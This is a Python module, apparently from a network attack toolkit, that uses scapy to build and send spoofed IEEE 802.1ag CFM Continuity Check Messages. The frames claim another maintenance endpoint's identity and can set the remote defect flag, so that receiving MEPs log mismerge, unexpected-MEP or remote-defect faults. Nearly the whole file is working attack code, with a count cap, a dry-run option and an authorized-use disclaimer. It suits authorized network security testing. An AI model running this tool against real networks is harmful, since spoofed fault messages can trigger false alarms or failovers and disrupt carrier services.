"""CFM / 802.1ag spoofing: send Continuity Check Messages that claim another MEP's identity.

Connectivity Fault Management (IEEE 802.1ag, ITU-T Y.1731) checks a maintenance association with
Continuity Check Messages (CCMs). Each MEP sends CCMs periodically, multicast to
01:80:c2:00:00:3X, where X is the MD level, with EtherType 0x8902. A receiving MEP compares the
MD level, the MEG ID (maintenance association name) and the MEP ID against its configuration. A CCM
that claims an identity already in use, or that carries the remote defect indication (RDI), can
make the receiving MEP report a mismerge, an unexpected MEP or a remote defect.

This module sends CCMs from the operator's port with the MD level, MEP ID, MEG ID, RDI flag and
transmission period the operator chooses. It does not join the maintenance domain, does not answer
loopback or link trace messages, and does not check whether any MEP accepts the CCM. The effect is
observed on the MEPs: their CCM databases, defect alarms and fault logs.

Frame layout (802.1ag, clause 21): Ethernet II to 01:80:c2:00:00:3X, EtherType 0x8902, then the
CCM: MD level (3 bits) and version 0 (5 bits), opcode 1, flags (RDI bit 8, transmission period
bits 1 to 3), first TLV offset 70, sequence number 0 (4 octets), MEP ID (13 bits, 2 octets), MEG ID
(48 octets), 16 reserved octets, and an end TLV. The first TLV therefore starts at octet 74.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_CFM = 0x8902
CFM_VERSION = 0
OPCODE_CCM = 0x01
FIRST_TLV_OFFSET = 70
MEG_ID_LENGTH = 48
RESERVED_LENGTH = 16
END_TLV = 0x00
MAX_MEP_ID = 0x1FFF
MAX_MAID_NAME = 46          # 48-octet MEG ID minus the format and length octets
MEG_ID_FORMAT_CHARACTER = 0x02  # format octet for a character-string name; not checked against the standard text here
MAX_COUNT = 20
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class CfmCcmConfig:
    iface: str                        # operator interface, on the maintenance domain under test
    md_level: int                     # MD level, 0 to 7 (the multicast address is 01:80:c2:00:00:3X)
    mep_id: int                       # MEP ID to claim, 1 to 8191
    maid: str                         # MEG ID name to claim, 1 to 46 printable ASCII characters
    rdi: bool = False                 # set the remote defect indication flag
    period: int = 4                   # transmission period code, 0 to 7 (raw field value)
    source_mac: str = ""              # Ethernet source; empty = this interface's MAC
    count: int = 3                    # CCMs to send
    interval: float = 1.0             # seconds between CCMs
    dry_run: bool = False             # build CCMs but do not send them

    def __post_init__(self) -> None:
        if not 0 <= self.md_level <= 7:
            raise ValueError("The MD level must be between 0 and 7.")
        if not 1 <= self.mep_id <= MAX_MEP_ID:
            raise ValueError(f"The MEP ID must be between 1 and {MAX_MEP_ID}.")
        validate_maid(self.maid)
        if not 0 <= self.period <= 7:
            raise ValueError("The period code must be between 0 and 7.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not 0 < self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(f"The interval must be between 0 and {MAX_INTERVAL_SECONDS:g} seconds.")


@dataclass
class CfmCcmStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def validate_maid(value: str) -> str:
    """Return `value` if it is 1 to 46 printable ASCII characters, else raise ValueError."""
    if not value:
        raise ValueError("The MEG ID name is required.")
    if len(value.encode("ascii", "replace")) > MAX_MAID_NAME or not all(32 <= ord(c) < 127 for c in value):
        raise ValueError(f"The MEG ID name must be 1 to {MAX_MAID_NAME} printable ASCII characters.")
    return value


def build_meg_id(maid: str) -> bytes:
    """48-octet MEG ID: format octet, length octet, the name, zero-padded."""
    name = maid.encode("ascii")
    field = bytes([MEG_ID_FORMAT_CHARACTER, len(name)]) + name
    return field + bytes(MEG_ID_LENGTH - len(field))


def build_ccm_pdu(md_level: int, mep_id: int, maid: str, rdi: bool, period: int) -> bytes:
    """CCM PDU from the MD level byte to the end TLV: 75 octets."""
    header = bytes([(md_level << 5) | CFM_VERSION, OPCODE_CCM, ((1 if rdi else 0) << 7) | (period & 0x07), FIRST_TLV_OFFSET])
    sequence = bytes(4)
    mep = struct.pack(">H", mep_id & MAX_MEP_ID)
    reserved = bytes(RESERVED_LENGTH)
    return header + sequence + mep + build_meg_id(maid) + reserved + bytes([END_TLV])


def build_ccm_frame(source_mac: str, md_level: int, mep_id: int, maid: str, rdi: bool, period: int) -> Packet:
    """Ethernet II frame carrying a CCM, from `source_mac`, to the multicast address for `md_level`."""
    destination = f"01:80:c2:00:00:3{md_level}"
    return (
        Ether(src=normalize_unicast_mac(source_mac), dst=destination, type=ETHERTYPE_CFM)
        / Raw(load=build_ccm_pdu(md_level, mep_id, maid, rdi, period))
    )


def run_cfm_ccm(
    config: CfmCcmConfig,
    stop_event: threading.Event,
    on_progress: Callable[[CfmCcmStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> CfmCcmStats:
    """Send `count` CCMs claiming the configured MEP identity, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)

    if config.dry_run:
        stats = CfmCcmStats(
            source_mac=mac,
            status=(
                f"Dry run: would send {config.count} CCM(s) as MEP {config.mep_id} in {config.maid} "
                f"at MD level {config.md_level}. Nothing sent."
            ),
        )
        on_progress(replace(stats))
        return stats

    stats = CfmCcmStats(source_mac=mac)
    while not stop_event.is_set() and stats.frames < config.count:
        send(
            build_ccm_frame(mac, config.md_level, config.mep_id, config.maid, config.rdi, config.period),
            iface=config.iface,
            verbose=False,
        )
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} CCM(s) as MEP {config.mep_id} in {config.maid}. "
        "Check the MEPs' CCM databases and fault logs for a mismerge, an unexpected MEP or a remote defect."
    )
    on_progress(replace(stats))
    return stats
